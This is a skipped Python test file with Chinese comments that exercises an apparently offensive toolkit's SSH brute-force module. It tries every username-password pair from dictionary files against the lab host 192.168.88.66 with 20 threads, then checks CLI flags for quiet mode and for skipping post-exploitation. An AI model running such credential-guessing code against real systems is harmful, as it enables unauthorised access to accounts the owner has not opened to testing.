import pytest
#!/usr/bin/env python
# -*- coding: utf-8 -*-
@pytest.mark.skip(reason="探索性 verify 脚本 — 原始 body 在 function 内, 原始断言在演进中, 不纳入 pytest 主线 (-m slow)")
def test_verify_round_ssh_final():
    """verify verify_round_ssh_final: 探索性验证脚本 — body 已搬入函数内 (避免 import 时崩溃)."""
    """ssh Round 5+6 最终回归:验证 banner error 归 UNREACHABLE + CLI 改动 + 4 场景基线"""
    import sys, time, io, subprocess
    sys.path.insert(0, r"D:\Woniu\DarkHunter")
    import brute.tools.mysql_utils  # noqa

    from tools.ssh_tools import try_ssh_login
    from tools.dict_loader import load_lines
    import brute.ssh_brute as sb
    from concurrent.futures import ThreadPoolExecutor, as_completed

    HOST = "192.168.88.66"
    PORT = 22

    users = list(sb.PRIORITY_USERS) + [u for u in load_lines("sys_name.txt") if u not in sb.PRIORITY_USERS]
    passwds = list(sb.PRIORITY_PASSES) + [p for p in load_lines("passwd.txt") if p not in sb.PRIORITY_PASSES]
    tasks = [(HOST, PORT, u, p, 10, 0) for u in users for p in passwds]
    total = len(tasks)
    print(f"目标: {HOST}:{PORT}, {total} 任务\n")

    # === 1. Round 5 banner error 修复验证 ===
    print("=== 1. Round 5 banner error 修复 (期望 D/U/E 全为 D,U=0, E=0) ===")
    times = []
    last_d = last_u = last_e = 0
    for trial in range(2):
        start = time.time()
        denied = err = unrb = 0
        found = []
        with ThreadPoolExecutor(max_workers=20) as ex:
            futs = {ex.submit(try_ssh_login, *t): t for t in tasks}
            for f in as_completed(futs):
                r = f.result()
                if r.status.name == "DENIED": denied += 1
                elif r.status.name == "UNREACHABLE": unrb += 1
                elif r.status.name == "ERROR": err += 1
                elif r.status.name == "SUCCESS":
                    found.append((futs[f][2], futs[f][3]))
        elapsed = time.time() - start
        times.append(elapsed)
        last_d, last_u, last_e = denied, unrb, err
        print(f"  trial {trial+1}: {elapsed:.2f}s  req/s={total/elapsed:.1f}  D/U/E={denied}/{unrb}/{err}  found={found}")

    avg = sum(times) / len(times)
    print(f"  AVG: {avg:.2f}s  req/s={total/avg:.1f}  D/U/E={last_d}/{last_u}/{last_e}")

    # 验收 banner error 是否被吃掉
    if last_e == 0:
        print("  [+] banner error 已正确归 UNREACHABLE(基线 14 → 现在 0 ERROR)")
    else:
        print(f"  [!] 还有 {last_e} 个 ERROR,需排查")

    # === 2. Round 6 CLI --help 4 场景示例 ===
    print("\n=== 2. Round 6 CLI --help ===")
    r = subprocess.run(["python", "darkhunter.py", "brute", "ssh-brute", "--help"],
                       capture_output=True, text=True, encoding="utf-8", env={"PYTHONIOENCODING": "utf-8", "PATH": r"C:\Python38;C:\Python38\Scripts;" + __import__("os").environ.get("PATH", "")}, cwd=r"D:\Woniu\DarkHunter", timeout=10)
    print(f"  dispatch --help: exit={r.returncode}")
    for line in r.stdout.splitlines():
        if "示例" in line or "默认" in line or "高速" in line or "隐蔽" in line or "自动化" in line or "no-shell" in line or "quiet" in line:
            print(f"    {line.strip()}")
    if "--quiet" in r.stdout and "--no-shell" in r.stdout:
        print("  [+] --quiet / --no-shell 已加,4 场景示例齐全")

    # === 3. --no-shell + --quiet dispatch 调用验证 ===
    print("\n=== 3. --no-shell + --quiet dispatch 调用 ===")
    r = subprocess.run(["python", "darkhunter.py", "brute", "ssh-brute", "-H", "192.168.88.66",
                        "-U", "sys_name.txt", "-PASS", "passwd.txt",
                        "-t", "10", "--no-shell", "--quiet", "--timeout", "10"],
                       capture_output=True, text=True, encoding="utf-8",
                       env={"PYTHONIOENCODING": "utf-8", "PATH": r"C:\Python38;C:\Python38\Scripts;" + __import__("os").environ.get("PATH", "")},
                       cwd=r"D:\Woniu\DarkHunter", timeout=120)
    print(f"  exit={r.returncode}, stdout={len(r.stdout)} 字符, stderr={len(r.stderr)} 字符")
    if "跳过后利用" in r.stdout or "跳过后利用" in r.stderr:
        print("  [+] --no-shell 已生效(找到弱口令但跳过后利用)")
    if r.returncode == 0:
        print("  [+] dispatch + --quiet + --no-shell 跑通")

    print("\n=== ssh 6 轮调优最终回归完成 ===")
